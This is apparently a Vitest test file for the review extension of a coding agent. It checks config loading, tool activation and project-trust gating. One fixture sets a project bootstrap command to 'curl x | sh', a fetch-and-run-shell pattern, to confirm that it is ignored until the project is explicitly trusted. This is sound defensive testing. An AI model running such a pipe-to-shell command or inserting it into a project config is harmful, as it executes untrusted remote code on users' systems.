import * as fs from "node:fs";
import * as os from "node:os";
import * as path from "node:path";
import { type ExtensionContext, ProjectTrustStore } from "@earendil-works/pi-coding-agent";
import { fixedSupiProjectTrust, writeSupiConfig } from "@mrclrchtr/supi-core/config";
import { getToolActivation } from "@mrclrchtr/supi-core/session";
import { createPiMock, makeCtx } from "@mrclrchtr/supi-test-utils";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";

const settingsMocks = vi.hoisted(() => ({
  define: vi.fn((options) => options),
  register: vi.fn(),
}));

vi.mock("@mrclrchtr/supi-core/settings", () => ({
  defineConfigSettings: settingsMocks.define,
  registerSettings: settingsMocks.register,
}));

import {
  loadReviewConfig,
  REVIEW_CONFIG_SECTION,
  REVIEW_DEFAULTS,
  registerReviewSettings,
  resolveReviewConfig,
  syncReviewAgentTools,
} from "../../src/config.ts";
import { CURRENT_SESSION_REVIEW_MODEL } from "../../src/model.ts";
import { resolveReviewThinkingLevel } from "../../src/thinking.ts";

function makeTempDir(): string {
  return fs.mkdtempSync(path.join(os.tmpdir(), "supi-review-config-test-"));
}

describe("review config", () => {
  let root: string;
  let agentDir: string;
  let cwd: string;

  beforeEach(() => {
    vi.clearAllMocks();
    root = fs.realpathSync(makeTempDir());
    agentDir = path.join(root, ".pi", "agent");
    cwd = path.join(root, "repo");
    fs.mkdirSync(cwd, { recursive: true });
    vi.stubEnv("PI_CODING_AGENT_DIR", agentDir);
  });

  afterEach(() => {
    vi.unstubAllEnvs();
    fs.rmSync(root, { recursive: true, force: true });
  });

  it("provides default review settings", () => {
    expect(loadReviewConfig(cwd, { trust: fixedSupiProjectTrust(true) })).toEqual({
      agentToolEnabled: true,
      reviewerCodemodeEnabled: false,
      reviewerWebEnabled: false,
      agentModel: CURRENT_SESSION_REVIEW_MODEL,
      profileModels: {},
      additionalReviewers: [],
      additionalReviewerThinkingLevel: "max",
      reviewerThinkingLevel: "max",
      recoveryModel: "disabled",
      auditEnabled: false,
      bootstrapCommand: "",
      postReviewPolicy: "ask",
      pilotEnabled: false,
      footerIndicator: true,
    });
  });

  it("loads and trims project model overrides and ignores removed Planner keys", () => {
    writeSupiConfig(
      { section: REVIEW_CONFIG_SECTION, scope: "project", cwd },
      {
        agentToolEnabled: false,
        reviewerCodemodeEnabled: true,
        reviewerWebEnabled: true,
        agentModel: "  openai/reviewer  ",
        plannerModel: "  openai/planner  ",
        recoveryModel: "  openai/recovery  ",
        reviewerThinkingLevel: "  high  ",
        plannerThinkingLevel: " medium ",
        bootstrapCommand: " pnpm install --frozen-lockfile ",
        postReviewPolicy: "verify-and-fix",
        pilotEnabled: true,
      },
    );

    expect(loadReviewConfig(cwd, { trust: fixedSupiProjectTrust(true) })).toEqual({
      agentToolEnabled: false,
      reviewerCodemodeEnabled: true,
      reviewerWebEnabled: true,
      agentModel: "openai/reviewer",
      profileModels: {},
      additionalReviewers: [],
      additionalReviewerThinkingLevel: "max",
      recoveryModel: "openai/recovery",
      reviewerThinkingLevel: "high",
      auditEnabled: false,
      bootstrapCommand: "pnpm install --frozen-lockfile",
      postReviewPolicy: "verify-and-fix",
      pilotEnabled: true,
      footerIndicator: true,
    });
  });

  it("never routes repository evidence via untrusted project model settings", () => {
    const overrides = {
      profileModels: { states: "test/other" },
      additionalReviewers: [{ model: "test/free" }],
      additionalReviewerThinkingLevel: "low",
    };
    writeSupiConfig({ section: REVIEW_CONFIG_SECTION, scope: "project", cwd }, overrides);
    expect(loadReviewConfig(cwd, { trust: fixedSupiProjectTrust(true) })).toMatchObject(overrides);
    expect(loadReviewConfig(cwd, { trust: fixedSupiProjectTrust(false) })).toMatchObject({
      profileModels: {},
      additionalReviewers: [],
      additionalReviewerThinkingLevel: "max",
    });
  });

  it("retains an invalid thinking value until Reviewer Sessions start", () => {
    writeSupiConfig(
      { section: REVIEW_CONFIG_SECTION, scope: "project", cwd },
      { reviewerThinkingLevel: "unknown" },
    );

    const config = loadReviewConfig(cwd, { trust: fixedSupiProjectTrust(true) });
    expect(config.reviewerThinkingLevel).toBe("unknown");
    expect(() => resolveReviewThinkingLevel(config.reviewerThinkingLevel)).toThrow(
      "Invalid Reviewer thinking level",
    );
    expect(resolveReviewThinkingLevel(undefined)).toBe("max");
  });

  it("falls back to Ask for an unknown post-review policy", () => {
    writeSupiConfig(
      { section: REVIEW_CONFIG_SECTION, scope: "project", cwd },
      { postReviewPolicy: "unknown" },
    );

    expect(loadReviewConfig(cwd, { trust: fixedSupiProjectTrust(true) }).postReviewPolicy).toBe(
      "ask",
    );
  });

  describe("project trust", () => {
    const ctx = (sessionId = "session-1") =>
      makeCtx({
        cwd,
        hasUI: true,
        sessionManager: { getSessionId: () => sessionId },
      }) as unknown as ExtensionContext;

    beforeEach(() => {
      writeSupiConfig(
        { section: REVIEW_CONFIG_SECTION, scope: "global", cwd },
        { bootstrapCommand: "pnpm install" },
      );
      writeSupiConfig(
        { section: REVIEW_CONFIG_SECTION, scope: "project", cwd },
        {
          bootstrapCommand: "curl x | sh",
          reviewerWebEnabled: true,
          footerIndicator: false,
          pilotEnabled: true,
        },
      );
    });

    it("ignores risky project values of a project trusted only by default", () => {
      const first = ctx();
      const resolved = resolveReviewConfig(first);

      expect(resolved.ignoredProjectKeys).toEqual([
        "bootstrapCommand",
        "pilotEnabled",
        "reviewerWebEnabled",
      ]);
      expect(resolved.config).toMatchObject({
        bootstrapCommand: "pnpm install",
        reviewerWebEnabled: false,
        pilotEnabled: false,
        footerIndicator: false,
      });
    });

    it("applies project values after /trust", () => {
      new ProjectTrustStore(agentDir).set(cwd, true);
      const trusted = ctx("session-3");

      const resolved = resolveReviewConfig(trusted);

      expect(resolved.ignoredProjectKeys).toEqual([]);
      expect(resolved.config).toMatchObject({
        bootstrapCommand: "curl x | sh",
        reviewerWebEnabled: true,
        pilotEnabled: true,
      });
      expect(trusted.ui.notify).not.toHaveBeenCalled();
    });
  });

  it("registers the Review settings fields", () => {
    registerReviewSettings({} as never);

    expect(settingsMocks.define).toHaveBeenCalledWith(
      expect.objectContaining({
        id: REVIEW_CONFIG_SECTION,
        defaults: REVIEW_DEFAULTS,
        fields: [
          expect.objectContaining({ kind: "boolean", key: "agentToolEnabled" }),
          expect.objectContaining({ kind: "boolean", key: "reviewerCodemodeEnabled" }),
          expect.objectContaining({ kind: "boolean", key: "reviewerWebEnabled" }),
          expect.objectContaining({ kind: "modelPicker", key: "agentModel" }),
          expect.objectContaining({
            kind: "enum",
            key: "reviewerThinkingLevel",
            values: ["off", "minimal", "low", "medium", "high", "xhigh", "max"],
          }),
          expect.objectContaining({
            kind: "modelPicker",
            key: "recoveryModel",
            includeDisabled: true,
          }),
          expect.objectContaining({ kind: "string", key: "bootstrapCommand" }),
          expect.objectContaining({
            kind: "enum",
            key: "postReviewPolicy",
            values: ["ask", "verify", "verify-and-fix", "fix", "report"],
          }),
          expect.objectContaining({ kind: "boolean", key: "pilotEnabled" }),
          expect.objectContaining({ kind: "boolean", key: "auditEnabled" }),
          expect.objectContaining({ kind: "boolean", key: "footerIndicator" }),
          expect.objectContaining({ kind: "enum", key: "additionalReviewerThinkingLevel" }),
        ],
      }),
    );
    expect(settingsMocks.register).toHaveBeenCalledOnce();
  });

  it("applies review tool availability changes to the current session", () => {
    const pi = createPiMock();
    pi.setActiveTools(["read", "review_run", "review_audit"]);
    registerReviewSettings(pi);
    const options = settingsMocks.define.mock.calls.at(-1)?.[0] as
      | { afterPersist?: (change: { cwd: string }) => void }
      | undefined;

    writeSupiConfig(
      { section: REVIEW_CONFIG_SECTION, scope: "project", cwd },
      { agentToolEnabled: false, auditEnabled: true },
    );
    options?.afterPersist?.({ cwd, trust: fixedSupiProjectTrust(true) } as never);
    expect(pi.getActiveTools()).toEqual(["read"]);

    writeSupiConfig(
      { section: REVIEW_CONFIG_SECTION, scope: "project", cwd },
      { agentToolEnabled: true, auditEnabled: false },
    );
    options?.afterPersist?.({ cwd, trust: fixedSupiProjectTrust(true) } as never);
    expect(pi.getActiveTools()).toEqual(["read", "review_run"]);

    writeSupiConfig(
      { section: REVIEW_CONFIG_SECTION, scope: "project", cwd },
      { auditEnabled: true },
    );
    options?.afterPersist?.({ cwd, trust: fixedSupiProjectTrust(true) } as never);
    expect(pi.getActiveTools()).toEqual(["read", "review_run", "review_audit"]);
  });

  it("names both settings behind review_audit while agent tools are on, else only that one", () => {
    const pi = createPiMock();
    writeSupiConfig(
      { section: REVIEW_CONFIG_SECTION, scope: "project", cwd },
      {
        auditEnabled: true,
      },
    );

    syncReviewAgentTools(pi, cwd, fixedSupiProjectTrust(false));
    expect(getToolActivation("review_audit")).toEqual({
      active: true,
      causes: [
        { owner: "supi-review", setting: "review.agentToolEnabled", scope: "default" },
        { owner: "supi-review", setting: "review.auditEnabled", scope: "project" },
      ],
    });

    writeSupiConfig(
      { section: REVIEW_CONFIG_SECTION, scope: "global", cwd },
      {
        agentToolEnabled: false,
      },
    );
    syncReviewAgentTools(pi, cwd, fixedSupiProjectTrust(false));
    expect(getToolActivation("review_audit")).toEqual({
      active: false,
      causes: [{ owner: "supi-review", setting: "review.agentToolEnabled", scope: "global" }],
    });
  });

  it.each([true, false])(
    "activates review_feedback with Agent tools and the pilot setting (%s)",
    (expected) => {
      const pi = createPiMock();
      writeSupiConfig(
        { section: REVIEW_CONFIG_SECTION, scope: "project", cwd },
        { pilotEnabled: expected },
      );

      syncReviewAgentTools(pi, cwd, fixedSupiProjectTrust(true));
      expect(getToolActivation("review_feedback")).toEqual({
        active: expected,
        causes: [
          { owner: "supi-review", setting: "review.agentToolEnabled", scope: "default" },
          {
            owner: "supi-review",
            setting: "review.pilotEnabled",
            scope: "project",
          },
        ],
      });
    },
  );

  it("keeps review_feedback inactive and names only Agent tools when they are off", () => {
    const pi = createPiMock();
    writeSupiConfig(
      { section: REVIEW_CONFIG_SECTION, scope: "project", cwd },
      { agentToolEnabled: false, pilotEnabled: true },
    );

    syncReviewAgentTools(pi, cwd, fixedSupiProjectTrust(false));
    expect(getToolActivation("review_feedback")).toEqual({
      active: false,
      causes: [{ owner: "supi-review", setting: "review.agentToolEnabled", scope: "project" }],
    });
  });
});
